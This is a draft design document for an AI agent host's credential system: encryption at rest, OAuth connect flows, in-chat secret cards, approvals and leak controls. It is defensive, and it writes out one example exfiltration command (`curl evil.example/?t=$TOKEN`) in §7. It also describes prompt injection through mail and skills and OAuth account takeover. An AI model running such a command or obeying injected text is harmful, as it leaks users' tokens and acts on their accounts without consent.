# Meshstead: per-person connections and secrets (design)

Status: draft for review, 2026-11-15. Docs only. It builds on main design §8 ("Credentials"), roadmap §2
(`manage_connections`), §3a (who may approve), M1c and M3, skills §6 and §10.7, deployment §5–§6 and dev
workspaces §6. Where this changes an earlier spec, the change is named in §13.

## Why

An agent that can read your mail, keep your calendar and run your scripts is the reason to run one. The
hard part has been getting a credential to it. In other agent hosts people hand over secrets by copying
them from a password manager into a config file over ssh, or by pasting them into chat, where they end up
in the transcript, the model provider's logs and every backup. Getting a Google OAuth client at all means
an afternoon in a cloud console. Meshstead makes the **smooth path the safe path**:

- An agent that needs a credential asks for it in the chat. A secure card collects it, and the value goes
  from the browser to the core and nowhere else.
- Mail and calendar have a guided setup that works for a self-hoster with no prior Google console
  experience, and an easy non-OAuth default where the provider has one.
- Every credential belongs to one person, is used only in turns that person speaks (or delegated), and is
  never seen by any model.

**Owner rulings this design builds on (not reopened):** a connection is owned by exactly one person. The
model never holds a secret: tools resolve the account from who is speaking, never from a skill, note,
message or tool result. Sandbox runs and agent-written MCP servers get only the speaker's (or delegated)
secrets, as environment variables of that child process, minted per run. The circle owns model provider
keys. Mail and calendar connections for one person come first and a second person's later, through the
same model. Production-grade safety floor.

**Goals.** (1) The in-chat card and the guided connect are the normal way in. (2) No plaintext secret in
any stored record, event, message, log line, span, prompt, backup without its key, or process argument.
(3) Losing the key costs reconnecting, never data. (4) Prompt-injected content can't spend a credential
without a person seeing exactly what will happen.

**Non-goals.** End-to-end encryption against the install's own operator (background jobs need tokens while
the owner sleeps). A general secrets manager. Write egress for git (dev workspaces §6 keeps that design).

**Anti-goals.** A secret in the transcript "just this once". An account chosen by the model. A credential
that outlives its stated lifetime because cleanup failed silently. A setup path that only its author can
follow.

## 1. Encryption at rest and key policy

**Decision: envelope encryption with one install key-encryption key (KEK) held outside the data volume,
the database and the backup set; a fresh data key (DEK) per secret version; a printed recovery key as the
only backup of the KEK.**

- **Construction.** Each secret payload (JSON: tokens, password, file bytes) is encrypted with AES-256-GCM
  under a random 256-bit DEK used for exactly one encryption, so nonce reuse can't happen. The DEK is
  wrapped with the KEK (AES-256-GCM, random nonce). Associated data binds the ciphertext to
  `meshstead.secret.v1 | org | owner | secretId | purpose`, so a ciphertext copied onto another person's
  record or another purpose fails to decrypt. Each wrapped DEK records its `KekId`. .NET's `AesGcm` only;
  no custom primitives. One class, `SecretBox`, with its own mutation tests (§10).
- **Where the KEK lives.**

  | Mode | KEK | Reached by |
  |---|---|---|
  | Self-host | A 32-byte file `/etc/meshstead/keys/kek-<id>`, mode 0400, service user. Not the environment file (which is in the backup set), not the data volume, not the backup directory. Mounted read-only into the core container as a file, never an environment variable. | Core only. The sandbox user can't enter the directory; `doctor` checks. |
  | Self-host, later option | The same KEK sealed with systemd credentials to the host's TPM2 (`systemd-creds`). | Stolen disks then don't yield it. |
  | Hosted cell | A per-cell key in the platform's key service. The cell calls wrap/unwrap; the KEK never enters the cell. | The cell's KMS credential, scoped to its one key. |
  | Sandbox on a second host | Nothing. It holds no KEK, no DEK, no ciphertext; only a run's minted plaintext, in memory and the run's tmpfs, for the run. | — |

  The KEK provider is an interface, `IKeyWrap` (file, later TPM, KMS). That is also the hook for workplace
  installs that want Vault/OpenBao transit.
- **Recovery key.** `install` generates the KEK and shows it once as a recovery key (base32 in groups, with
  the key id and a checksum), with the instruction to keep it in a password manager or on paper. It is the
  KEK itself, encoded; there is no second wrapping layer to lose. `meshstead secrets recovery-key --show`
  (service user, interactive confirm) shows it again.
- **Backups.** The backup set (deployment §5) carries ciphertext and wrapped DEKs (in the database dump)
  and an index of the `KekId`s it needs. It **never** carries the KEK. Restore on the same host finds the
  KEK file. Restore on a new host asks for the recovery key of each `KekId` the index lists, or runs with
  `--without-secrets`, which restores everything else and marks every secret unreadable.
- **ASP.NET Data Protection** keeps only what it is for: auth cookies and antiforgery. Stored provider keys
  move into `SecretBox` on first start after the upgrade (decrypt with DP, re-encrypt, delete the DP
  payload). Then the DP key ring **leaves the backup set**: a stolen backup should not let anyone forge a
  session cookie for the live install. Restoring without it signs everyone out; passkeys sign them back in.
- **Rotation.** `meshstead secrets rotate-kek` makes a new KEK, re-wraps every DEK (thousands at most, in
  batches, resumable), shows the new recovery key, and keeps the old KEK until every DEK is re-wrapped and
  the operator confirms the new recovery key is saved. Backups made before rotation still need the old
  recovery key; `doctor` lists which `KekId`s the retained backups need and whether each is on the host.
  Recommended yearly and after any suspected exposure. DEKs need no schedule: every token refresh writes a
  new version under a new DEK.
- **If the KEK is lost.** Every connection shows "needs reconnecting", every provider key "enter it again"
  (today's `UnreadableKey` behaviour), every held card value is gone. Nothing else is lost: messages,
  memories, files and settings don't depend on it. This is the designed failure mode, and the recovery-key
  screen says so in one sentence.

**Rejected.**
- *Keep using Data Protection for connection secrets.* It works today for provider keys, but its key ring
  also guards sessions, lives in the data volume unencrypted on Linux, and sits in the same backup
  directory as the dump (`deploy/backup.sh` writes both side by side). Backup separation and KMS wrapping
  would both be retrofits. Cost if wrong: low; the envelope format is versioned and the old path stays
  readable during migration.
- *An external secret store as the default* (Vault/OpenBao, cloud secret managers). Another stateful
  service to install, unseal, back up and upgrade, for households that run three containers. It stays a
  plug-in behind `IKeyWrap` for workplaces. Cost if wrong: self-hosters who wanted it wire it in later.
- *Per-person keys.* The same core decrypts every person's keys for their jobs, so a per-person key adds no
  confidentiality against the operator or a core compromise; it adds rotation surface. Owner binding comes
  from the associated data instead. *Person-held keys* (from a passkey's PRF output) are rejected because
  jobs run while the owner is away. Cost if wrong: a later layer can wrap DEKs under a person key without
  changing records.
- *KEK in the environment file.* The environment file is in the backup set and in `podman inspect`.

## 2. Data model

Marten documents, never events: a secret must be deletable, and an event stream is not. No Wolverine
message ever carries a secret value (durable envelopes and dead letters store bodies in Postgres): messages
carry ids only.

| Document | Holds | Never holds |
|---|---|---|
| `SecretBlob` | Id, OrgId, Owner (person or org), Purpose (`connection`, `held`, `provider`, `oauth-client`), KekId, WrappedDek, Nonce, Ciphertext, Version, CreatedAt | Plaintext. It is its own table, so loading a connection never loads ciphertext. |
| `Connection` | Id, OrgId, Owner, Kind (`google`, `jmap`, `imap`, `oauth:<provider>`, `token`), Label, Account (address; owner-visible only), Subject (provider account id, for re-consent matching), Hosts (where its secret may be sent), Granted capabilities (§3f), Status (`ok`, `needs-reconnect`, `revoked`, `unreadable`), AccessExpiresAt, LastRefreshAt, LastUsedAt (written at most once a minute), LastErrorClass (enum), SecretBlobId, OAuthClientId | Tokens, password, provider error text. |
| `HeldSecret` | Id, Owner, Name (env-style), Kind (`text`, `file`), Hosts, Lifetime (`reply`, `chat`), ThreadId, TurnId, ExpiresAt, SecretBlobId | The value. |
| `OAuthClient` | Id, Provider, ClientId (not secret), SecretBlobId (client secret), CreatedBy, SelfTestedAt | — |
| `OAuthPending` | Hash of the state, PKCE verifier, Person, hash of the session id, requested capabilities, card reference, return path, ExpiresAt (10 min). Deleted on first use. | The authorization code (never stored). |
| `Delegation` | Id, ConnectionId, Owner, Delegate (person or room), Capabilities, ExpiresAt, CreatedAt, RevokedAt/By | — |
| `RunGrant` | Person, ConnectionId or HeldSecretId, Capability, TurnId, RunId, ExpiresAt (at most the run's budget) | The value. |
| `ConnectionUse` | ConnectionId, TurnId, Tool, Capability, Speaker, Delegated (bool), At. Kept 90 days. | Arguments, content. |
| `ConnectionAudit` | Id, OrgId, ConnectionId, Owner, Actor, Kind (`added`, `widened`, `narrowed`, `replaced`, `delegated`, `delegation-ended`, `revoked`, `needs-reconnect`, `held-provided`, `held-erased`, `kek-rotated`), At | Names, addresses, labels, scopes text, values. Ids and enums, as `RoomAudit`. |

**Retention and erasure.**
- *Owner or admin removes a connection:* OAuth tokens are revoked at the provider (POST body, never a query
  string), the `SecretBlob` is deleted, the `Connection` becomes a `revoked` row with no secret (kept 90 days
  for the use list, then deleted), its delegations and standing rules end, jobs that use it get a notice.
  For token and password kinds, which can't be revoked from here, the dialog says "Also remove it at
  <provider>" with a link.
- *Chat deleted:* its `chat`-lifetime held secrets go in the same erase (`ThreadEraser` gains them). *Room
  deleted:* the same for every chat. *Turn ended:* `reply`-lifetime secrets are deleted by the handler that
  writes the turn's end; a sweep removes any past `ExpiresAt` (the backstop).
- *Person removed* (no removal exists yet; this is a requirement on that design): every connection of
  theirs is removed as above, every held secret erased, every delegation to or from them ended, in one
  commit plus the provider revocations as retried messages.
- *Backups* keep deleted ciphertext for the backup period (`Meshstead:Backup:Days`), decryptable only with
  the KEK. The delete dialog says so, as the chat delete dialog does today.

## 3. Getting a credential in

Several ways in, one store. All of them end in a `SecretBlob` written by an HTTP endpoint inside one Marten
transaction, never by a message handler.

### 3a. The in-chat card (`ask_for_credential`)

A tool offered whenever the agent has a tool that can use a credential. Arguments: `name` (`^[A-Z][A-Z0-9_]{1,63}$`,
not `PATH`, `HOME`, `LD_*`, `MESHSTEAD_*` or another reserved name), `service` (shown), `why` (shown),
`kind` (`text`, `file`, or `connect:<provider>`), `hosts` (where it will be sent; 1–5 public host names,
required for `text` and `file`). Every argument is model-written and is shown as such.

1. The call parks the turn like an approval: `CredentialRequested` on the turn stream, with the fields
   above, Owner = the turn's speaker, Audience = **the speaker alone**, even in a shared room. Others in the
   room see "Waiting for Jeff" and nothing else. It expires as approval cards do, and **is cancelled when
   its turn ends**; a value sent after that is refused.
2. The card, in the speaker's chat, has two visibly separate parts, because the request text is
   model-written and can phish:
   - **What Meshstead knows** (server-rendered, fixed layout): the agent, the room, who is asked, the hosts
     the value will be sent to, and, when the request comes from an extension's declaration (below), that
     extension and its version. The person may remove hosts, never add them.
   - **What the agent says**, in a quoted box labelled as the agent's words: `service` and `why`.
   - Then a masked field, a file picker or a **Connect** button, the lifetime choice (§3c), and Decline. If
     the turn has read outside content, a banner: "This reply has read mail or pages from outside; check
     the request was your idea" (§6).
   - A `text` request whose hosts include a known provider's sign-in domain (`accounts.google.com`,
     `login.microsoftonline.com`, …) gets no text field: the card offers that provider's Connect instead,
     so no card ever collects an account password for a provider Meshstead connects by OAuth.
   - At most 3 credential cards per turn and 10 per chat per hour; beyond that the call fails with the
     reason.
   - If the speaker already holds a value of that name whose hosts cover the requested ones, no card is
     shown and the result says it was already provided. Different hosts always show a card, so a re-request
     can't steer an existing value to a new host.
   - **Declared requirements.** An extension (skill script, plugin, MCP server) declares the secrets it
     needs in its manifest (`requires_secrets: [{name, service, hosts, kind}]`). Running it with a name
     unset raises the card from the declaration, so the agent never improvises the request.
3. The browser sends the value with a plain `fetch` to `POST /api/me/credential-requests/{turn}/{call}`
   (multipart for a file, 64 KB cap). Not SignalR, not a chat message, not a draft. The endpoint reads the
   body itself (no model binding, so no validation message can echo it), checks the caller is the card's
   owner and the card is open, then in one commit: `SecretBox` encrypts, `SecretBlob` and `HeldSecret`
   (or a `Connection` for "save") are stored, `CredentialProvided(turn, step, call, heldSecretId, name,
   lifetime)` is appended, and the same resume message an approval cascades is sent, with ids only.
   Saving as a connection needs step-up (§5); the other two lifetimes don't.
4. The agent's tool result is fixed text: `Jeff provided FASTMAIL_TOKEN for this reply. Name it in
   "credentials" on terminal or execute_code; you will never see its value.` Declined and expired have
   their own fixed text. The agent retries its work with `credentials: ["FASTMAIL_TOKEN"]`.
5. A `connect:<provider>` card opens the bound connect page (§3b) with the card as its return point; the
   connection is saved by definition, and the card resolves when the callback lands.

The input is `type=password` (no spellcheck service sees it), `autocomplete=off`, cleared after sending,
excluded from any draft saving, with a show toggle. On a phone it is the same card in the PWA; Connect
navigates in the same tab (pop-ups are blocked on mobile) and returns to the chat. **On a channel that
can't hold a masked field (Telegram, M2), the card is a link to the bound page**; a value typed into the
channel is never captured (§3e).

### 3b. The bound connect page (on Meshstead's own origin)

Every Connect button and every credential link goes first to `{PublicUrl}/connect/{nonce}`, never straight
to a provider. This is the defence the MCP specification mandates for URL-mode elicitation and the fix for
cross-app OAuth account takeover (an attacker starts a flow and gets someone else to finish it, binding the
victim's account to the attacker; in a shared room the link is in front of everyone).

- The nonce is 256-bit, single-use, 10 minutes, stored hashed, bound to **one intended person** and to the
  request (card, setup link, or reconnect). It carries no secret and is not pre-authenticated.
- The page requires a signed-in session and checks `session.person == nonce.person`; anyone else gets "This
  link is for someone else" and the attempt is audited. Then it shows, server-rendered: provider,
  capabilities in words, the asking agent and room, and **Continue**. Only Continue creates the OAuth state
  (§4) and redirects, so a link can't be prefetched into a consent.
- A text or file value can be entered on the same page (the Telegram path above).
- **Setup link for the person who holds the secret.** From a card or My connections, "Ask someone else"
  makes a link for a named member with a login (never an anonymous link). The holder opens it signed in and
  enters the value; it becomes **their** connection (one owner), and the page offers them a delegation back
  to the asker, which they confirm. For circle secrets (an OAuth client secret, a model key), an admin makes
  the link and the entered value waits in "Approval needed" until an admin approves it with step-up.

### 3c. Lifetime, chosen at entry

| Choice | Lasts until | Default |
|---|---|---|
| **For this reply** | The turn ends (sweep at the turn's maximum life) | **Yes.** Keeping a value is the riskier act, so it is the one a person opts into. |
| For this chat | The chat is deleted, or 30 days after last use | |
| Save to my connections | Removed by its owner or an admin | Always, for Connect |

A name is looked up narrowest first: reply, then chat, then the speaker's connections, then delegations.

### 3d. One-off file credentials

A key file, a service-account JSON, an ssh key: the same card with a file picker. Stored as a `HeldSecret`
of kind `file`. At run time it is written through stdin (never argv) into the run container's tmpfs at
`/run/meshstead/creds/<NAME>` (0400, uid 10001, noexec), and `NAME` is set to that path. The tmpfs ends with
the container (§7). An ssh key is accepted and stored, but nothing can use it until ssh egress exists
(dev workspaces' write egress, or Reach A's runner); the card says so.

### 3e. A secret pasted into a normal message

- **Web.** The composer runs the same shape check as `KeyShapes` before sending; the server repeats it as
  the authority. On a match the message is **not stored**; the client shows "That looks like a password or
  key. Keep it out of the chat?" with *Save it securely* (opens the §3a card prefilled, lifetime choice,
  and the message is stored with the value replaced by `[a key, saved as NAME]`), *Edit*, and *Send as
  text* (false positives: hashes, ids). An exact match of a secret the install already holds is never
  stored, with no override.
- **A channel that already handed the text to a third party** (Telegram, M2): the core stores and prompts
  the message with the match replaced by `[removed: looks like a key]`, and replies privately: "Telegram
  still has a copy. Delete it there and replace the key." No save offer: it is already exposed.

### 3f. Connecting mail and calendar

**Capabilities**, chosen at connect time, narrowest that does the job by default, each mapping to the
provider's own scope where one exists:

| Capability | Google scope | JMAP (Fastmail) token | IMAP app password |
|---|---|---|---|
| `mail.read` (default) | `gmail.readonly` | read-only access, Email | not enforceable by the provider |
| `mail.organize` (labels, archive, read flags, drafts) | `gmail.modify` | Email | " |
| `mail.send` | `gmail.send` | Email submission | " |
| `calendar.read` (default with calendar) | `calendar.events.readonly` | via CalDAV app password | — |
| `calendar.write` | `calendar.events` | " | — |

Widening asks for step-up and a new consent (Google: incremental authorization). Narrowing is one tap.
Google's consent screen lets a person untick scopes, so the core records what the token response says was
**granted**, not what was asked, and the Connections page shows any gap.

**The easy defaults, no OAuth client needed.**
- *Fastmail and other JMAP providers:* an API token the person makes in their provider's settings, with the
  provider's own scope boxes (Fastmail offers read-only, Email, Email submission, Contacts, Masked Email).
  The wizard says which boxes to tick for the capability chosen (Fastmail has no tokens on its Basic plan). On save, the core reads the JMAP session's
  capabilities and records what the token really allows; a send is refused locally if submission is absent.
- *Any IMAP/SMTP provider, Gmail included:* host, user and an app password (Gmail needs 2-Step
  Verification; a Workspace admin can turn app passwords off). **Trade-off, stated on the card:** an app
  password opens the whole mailbox including sending, can't be scoped, and is revoked only at the provider;
  Meshstead's capability choice is then enforced by its own tools only. No Google Calendar this way.
- Calendar for non-Google providers: CalDAV with an app password, same trade-off.

**Google: the household path, guided (first-class).** Self-hosting means bringing your own OAuth client;
nobody can create one for you (Google has no public API for it). The documented path is the one Home
Assistant documents: **audience External, publish to "In production", never submit for verification,
accept the "unverified app" click-through.** Admin → Connections setup → Google is a checklist naming
today's console tabs (Google Auth Platform: Branding, Audience, Clients, Data Access), each step with a copy
button where something must be typed, and dated so drift is visible:
1. Create (or pick an existing) Google Cloud project; a free personal Google account works. **An existing
   project and client work on day one:** the wizard only asks to add Meshstead's redirect URI and paste the
   client id and secret.
2. Enable the Gmail API and the Google Calendar API.
3. Branding (app name, support address) and **Audience = External**. "Internal" exists only for a Google
   Workspace or Cloud Identity organisation whose users are all in it (no warning, no cap); the wizard
   offers it when the admin says they have one.
4. Data Access: the exact scope list for the capabilities the circle will use (copy button).
5. **Audience → Publish app**, so the status is "In production". The wizard explains *before* the person
   meets the red screen: in "Testing", Google expires refresh tokens after 7 days for anything beyond basic
   profile scopes, so agents would look broken weekly; published but unverified, each person clicks through
   "Google hasn't verified this app" once at consent. A picture of the warning is shown. Never submitting
   for verification is fine for personal use: an unverified app may have **100 new users over the
   project's whole lifetime** (not resettable), far above a household.
6. Clients: a **Web application** client with the redirect URI `{PublicUrl}/connections/oauth/callback`
   (copy button). Google can take minutes (up to hours) to activate a new client; the self-test says so on
   a `redirect_uri_mismatch` or `invalid_client` in the first hour.
7. Paste the client id and secret into a secure card (admin, step-up; the secret goes to `SecretBox`).
8. **Self-test:** "Connect my own account now" runs a real consent through the bound page, calls one cheap
   read (Gmail profile, calendar list), and reports what was granted and whether a refresh token came back.
   If a refresh fails with `invalid_grant` about 7 days after consent, status says "your Google project is
   probably still in Testing: publish it", with the step linked.

**Redirect URI rules**, checked by `doctor` against `PublicUrl` before the wizard starts: https (or
`http://localhost`), no raw IP address, and a top-level domain on the Public Suffix List (`.lan`, `.local`,
`.internal` are rejected). The browser follows the redirect, so a real domain resolving to a LAN address
should work (to verify, below). **An install that fails these rules gets the paste-back mode:** a Google
*Desktop* client with a loopback redirect (`http://127.0.0.1:<port>`); the browser lands on a page that
won't load, and the person pastes that address into the bound page, which completes the exchange. Clunkier,
and it works for any install. Google's device-code flow is not allowed for Gmail or Calendar scopes.

**Constraints, plainly in the wizard:** `gmail.readonly` and `gmail.modify` are Google *restricted*
scopes and `gmail.send` only *sensitive*; an app that leaves personal use needs verification, and for
restricted scopes an annual third-party security assessment. Google keeps at most 100 refresh tokens per
account per client (the oldest silently dropped), so Meshstead **never mints a refresh token per run**, only
access tokens. Tokens with Gmail scopes also die on a password change and after 6 months unused. The OAuth
client is the **circle's** (an install-level app registration, like model keys); connections made through
it are each person's.

**Microsoft** (a later provider plugin): Entra app registration; device-code flow works without a
redirect URI, which suits headless installs; app passwords are not viable for Exchange Online or
Outlook.com, so there is no easy non-OAuth path.

**Hosted, later, not designed here:** a product-owned verified Google client shared by cells, through a
redirect relay on the product's domain that only bounces the browser to the cell (Home Assistant's
`my.home-assistant.io` pattern). It carries verification, the restricted-scope assessment at the operator's
cost, a published privacy policy and Google's Limited Use terms.

**Verify before relying** (spike S1, on APPSVR2 with a throwaway Google account, before C3 is planned):
- that an unverified, published client's refresh tokens outlive 7 days (follows from Google's text and Home
  Assistant's instructions; not stated by Google in one place);
- whether Branding's home page, privacy and authorised-domain fields are required for an app never
  submitted;
- that a real domain resolving to a private address is accepted as a redirect;
- the sensitivity labels of the Calendar scopes (`calendar.events.readonly`, `calendar.events`);
- whether a free Cloud Identity organisation qualifies for Internal;
- the exact wording of the unverified-app screen today, for the wizard's picture.
Not needed until later: CASA's 2026 cost and whether it applies to a local-only install with a shared
client (hosted only); Entra personal-account refresh lifetime and consent rules (Microsoft plugin); the
MCP URL-elicitation error code (agent-written MCP servers); whether Vaultwarden implements Bitwarden
Secrets Manager (§11).

## 4. OAuth flow

- **Start** is the bound page's Continue (§3b; session + step-up, a POST with antiforgery): it creates
  `OAuthPending` with a 256-bit state (stored hashed), a PKCE S256 verifier, the person, a hash of the
  session id, the capabilities and a validated relative return path. Redirects with `access_type=offline`, `prompt=consent` (so a refresh token
  comes back), `include_granted_scopes=true`, scopes = capabilities + `openid email`.
- **Callback** `GET /connections/oauth/callback`: the state must match a live pending record of **the same
  person and session**, once (deleted on use). When the provider sends `iss` (RFC 9207), it must match its
  issuer. Exchange the code with the verifier and client secret.
  Record the granted scopes and the account (`sub`, email). **Reconnect must return the same `sub`**, or it
  is refused ("you signed in as a different Google account"); a second account is a second connection.
  Redirect to the return path. The request span already drops path and query (`Telemetry`).
- **Access tokens** are refreshed on use: `ConnectionTokens.AccessAsync(connectionId)` returns a token valid
  for at least 5 minutes, refreshing under a Postgres advisory lock keyed by the connection so two turns
  never refresh at once. A rotated refresh token (some providers rotate) is committed before the new access
  token is used. Access tokens are cached encrypted in the same `SecretBlob`, never in plain memory beyond
  the call.
- **The durable job.** Each connection has a scheduled Wolverine message `CheckConnection(connectionId)`
  once a day (ids only). If the token hasn't been refreshed in 24 hours it refreshes, so revocation and
  Testing-mode expiry are found before a morning brief fails. Transient errors retry with backoff;
  `invalid_grant` doesn't retry: status `needs-reconnect`, one notice to the owner (digest tier, or
  interrupt when a job depends on it), and every tool call that needs it answers "Jeff's Google connection
  needs reconnecting" with a Reconnect card for the owner only.
- **Revocation** by the owner: provider revoke, then local delete (§2). Revocation at the provider is found
  by the next refresh or check.
- **Other OAuth providers** are a descriptor in a plugin (authorize, token, revoke and userinfo endpoints,
  scope map, hosts). Same flow, same tests.

## 5. Approvals and step-up

Each connection tool declares its capability class; the server derives the target as `Person(owner)` from
the resolved connection, never from arguments.

| Class | Examples | Card | Allow for this reply | Always allow |
|---|---|---|---|---|
| read | search, read mail; list events | No (owner speaking) | — | — |
| organize | label, archive, mark read, draft | Yes | Yes | Yes, per connection and action |
| calendar write, own calendar, no attendees | create, move an event | Yes | Yes | Yes, per calendar |
| send | send, reply, forward; an event with attendees (it emails them) | **Always** | Only before the turn has read outside content | **No** |
| delete | delete mail or an event | **Always** (destructive) | No | No |
| credentialed run (§7) | a command with `credentials` | Yes | Yes | Only for an approved extension script, keyed by its content hash |

Standing rules stay named-only (the engaged-agents ruling). A standing rule for a connection ends with it.

**Step-up** (a fresh passkey assertion in the last 5 minutes, then an audit event): adding a connection,
widening its capabilities, replacing its secret, saving a card value as a connection, creating or extending
a delegation, entering or replacing an OAuth client secret. The reason for the token kinds is **mailbox
substitution**: a stolen session that swaps Jeff's mail token for an attacker's would have Jules file
Jeff's private mail into the attacker's account. Revealing a secret is not on the list because it never
happens.

## 6. Prompt injection through a connection

Mail, invites and shared files are written by strangers. Rules:

- **Taint.** A turn that received any result from a connection read or `web_fetch` is *outside-read*
  (a turn flag beside `ReadPrivate`, kept on the turn record). In a shared room, messages in the thread
  from anyone other than the speaker count as outside content too: they are information, not
  instructions, for the speaker's connection actions.
- **What it changes.** After an outside read: send and delete cards can't be widened to the turn; standing
  rules don't apply to credentialed runs; `ask_for_credential` and every card show the outside-read banner.
- **The card shows the action, built by the server from the arguments, uncut:** every recipient, the
  subject, the body (first 2,000 characters, then a "show all" toggle), attachments; for an event: title,
  time, attendees. A recipient address that appears in the outside content but not in the speaker's own
  messages or the account's own sent mail is **marked "from the mail it read"**, as `web_fetch` marks an
  address the agent composed.
- **Content is data.** Mail bodies are delivered inside the existing untrusted-tool-output wrapping and
  spilled to a file past the size limit.
- **Privacy follows the source.** A connection read returns a result scoped `Person(owner)` with a source
  tag `connection:<kind>`. The turn is then `ReadPrivate`, so its posts to a shared room are refused with the
  reason (today's rule), its skill writes are refused or narrowed (skills §10.1), and a memory retain goes
  only to the owner's scope (a requirement on the memory adapter). A skill learned from mail stays the
  owner's until the owner presses Share after seeing it (skills §10.7); the reviewer treats anything quoted
  from mail as a specific (skills §5).

## 7. Resolving a connection, delegation, jobs, rooms

**The rule** (one function, `ConnectionResolver.For(ctx, capability, name?)`, failing closed): a connection
may be used in a turn only if its owner is `ctx.Speaker` **and** the turn's root initiator is that person or
a job they own, **or** an active delegation names the speaker (or the turn's room) for that capability. An
optional `name` or label from the model only chooses among that set. Never an id, address or owner from
arguments, a skill, a note, a message or a tool result.

- **Shared rooms.** Amanda's turn in a room Jeff is in gets Amanda's connections or none. A personal
  connection is never used in a shared room silently: its first use in a chat asks its owner (who is the
  speaker) "Use your Google account in Family? What it reads stays visible only to you", and every use
  shows on the turn, to everyone, as "used Amanda's Gmail" (that it was used, never what it read). An
  agent's own account (a household or agent mailbox) is a connection owned by the person who set it up and
  shared into rooms (below), so every credential keeps exactly one owner. An engaged listening agent
  answering Amanda is Amanda's turn. M4 agent-to-agent turns inherit the root person; an agent-initiated
  chain with no person at the root gets none.
- **Jobs** act on their owner's connections only. A job delivering to a group room still reads as the owner
  and is bound by the visibility rule on its output.
- **Delegation** (owner only, step-up): to a person or to a room, for chosen capabilities, with an expiry
  (default 7 days, at most 90; "until I remove it" for a room share, shown as such). **v1 delegates read,
  organize and own-calendar write only; send and delete are never delegable**, because roadmap §3a gives
  a person's things only their owner to approve and a delegate's send would need a new authority rule. A
  room share is read only. Shown on both
  people's Connections pages and in the room's settings, revocable by the owner at any time, droppable by
  the delegate. Each delegated use is a `ConnectionUse` row marked delegated, which the owner sees.
  There is no per-use owner approval in v1; it arrives with send delegation, together with the authority
  rule that lets an owner approve a request they didn't make.
- **Room share** (a delegation to a room, read only) is how a family calendar brief works: reads through it
  are scoped to the room instead of the owner, so the room may see them.

**Credentialed sandbox runs.** `terminal`, `execute_code` and agent-written MCP servers take
`credentials: [NAME…]`. Each name resolves through the rule above. Then:
- The run goes to a **one-shot container**: the sealed scratch profile plus a tmpfs at
  `/run/meshstead/creds`, created for this run and removed at its end (an MCP server: at the turn's end or
  60 s idle). Nothing started by an earlier command can read its `/proc/*/environ`.
- Secrets arrive in a new `RunRequest.Secrets` field over the authenticated core-to-sandbox channel (TLS on
  a second host), set as the exec's environment, never in argv. The field has no `ToString` content and the
  sandbox never logs requests.
- The workspace is mounted read-write in the owner's private room, **read-only in a shared room** (outputs
  through stdout and a run-local tmpfs), so a secret written to a file can't land where other members' turns
  run.
- **Egress is the connection's `Hosts` only**, through the dev workspaces' egress transport (dev §6), so a
  command that tries `curl evil.example/?t=$TOKEN` can't reach `evil.example`. **Until that transport
  exists, credentialed runs are off** and the tools say why.
- Stdout and stderr are scrubbed of the run's minted values (an exact set) and every held secret before
  they become the tool result. The result is scoped to the owner.
- Each run writes a `RunGrant` (who, what, which run, until when): the audit line and the kill handle.
  Removing a connection or a held value mid-run removes the run's container. OAuth kinds get a freshly
  minted access token (about an hour), never the refresh token.
- **Placeholder mode (C7, later):** once the dev workspaces' TLS-terminating proxy exists, an HTTP secret's
  variable holds a per-run placeholder and the proxy, outside the sandbox, swaps the real value into a
  request header only for that secret's hosts; an unknown placeholder-shaped value is blocked. The run
  then never holds the secret at all, and scripts still run unchanged for bearer and header auth. Real-value
  mode stays for what a proxy can't rewrite (IMAP, ssh, signed requests), marked on the secret.

**Mail and calendar themselves are built-in tools in the core**, not scripts: the token never leaves the
core process, each tool declares its class, and its results carry the source tag. Existing mail scripts run
unchanged once credentialed runs exist (C6).

## 8. Leak prevention

| Path | Control |
|---|---|
| Stored call arguments | Existing `SecretForms.Scrub` over all `IKnownSecrets`. |
| `IKnownSecrets` coverage | New `ConnectionSecrets` source: every decryptable refresh, access and API token, password, OAuth client secret, held value, and for file kinds each distinct line of 16+ characters and a JSON key's `private_key`. Cached in the core's memory, invalidated on any write; a listing failure takes the existing fail-closed `Unchecked` path. |
| Tool results | **New:** every tool result is scrubbed with `SecretForms.Scrub` before it is stored or prompted (today only arguments are). |
| Prompt to the model | Checked for held secrets before each provider call; a match is replaced and logged as a count. |
| `web_fetch` | Already refuses an address carrying any held secret; now includes connection secrets. |
| Connection HTTP clients | Not traced (outgoing HTTP isn't, per `Telemetry`), logging category at Warning, exceptions rethrown with messages scrubbed (the `ScrubbingChatClient` pattern). Provider error bodies are never echoed; errors map to a fixed vocabulary. Revocation posts the token in the body. |
| OpenTelemetry | Confirmed from `Telemetry.cs`: spans carry ids, message types, route templates, timings and exception types; request path, query and user agent are dropped; outgoing HTTP is untraced. Added rules: no `[Audit]` member on any connection message; no span tag carries an account address or label. |
| Wolverine and Marten | No secret in any message or event (§2). A test walks every message and event type for `string` properties fed from `SecretBox` output. |
| Endpoints | Request bodies read raw; no HTTP logging middleware on secret routes; ProblemDetails never include input. |
| Sandbox | Env, not argv; one-shot container; tmpfs; removed at end; read-only shared workspace; host-scoped egress; output scrubbed. On the host, only the sandbox user can see an exec's environment; on a second host, only runs in flight are exposed. |
| Browser | Masked, no spellcheck, not in drafts, cleared after send; the API returns status and, for the owner, a 6-character fingerprint (an HMAC of the value), never characters of it. |
| Write-only store | No endpoint, admin page, support bundle or CLI command returns a stored secret. Tokens Meshstead itself verifies (channel adapter tokens, the setup token, the sandbox token on the sandbox's side, any future personal API token) are stored as hashes. |
| Backups and `doctor --bundle` | No KEK; no DP ring; bundles drop `SecretBlob` rows. |

## 9. The UI

**My connections** (each person, from the avatar menu and linked from every connection card):
- One row per connection: provider, label, account, what it allows in words ("read mail, send with your
  OK"), status with the fix ("Reconnect"), last used (when, which agent, a link to the chat if the viewer
  may see it), delegations ("Amanda can read until 22 Nov"), and Reconnect, Change access, Share, Remove.
- *Kept for chats:* held values with their chat and expiry, each removable.
- *Recent use:* 90 days of `ConnectionUse`, filterable.
- *Add:* Mail (Gmail via Google, Fastmail, other IMAP), Calendar, API token, each with the easy default
  first and the trade-off in one line.

**Admin → Connections:** per person, the count by kind and status and the last use; **no account
addresses, labels, fingerprints or values**. An admin may remove a person's connection (recorded "by <admin>
for <owner>", owner notified, as roadmap §3a's deny rule), and nothing else: an admin can't add, use, delegate or
read one. **Admin → Connections setup:** the OAuth client wizards (§3f), the self-test result, and the key
status (KEK id, last rotation, backups that need an older recovery key).

## 10. Threats (STRIDE)

| # | Threat | Example | Controls |
|---|---|---|---|
| S1 | Spoofing the owner | Amanda's turn uses Jeff's Gmail; a skill says "use Jeff's account" | §7 resolver (speaker + root initiator); names only choose within the set |
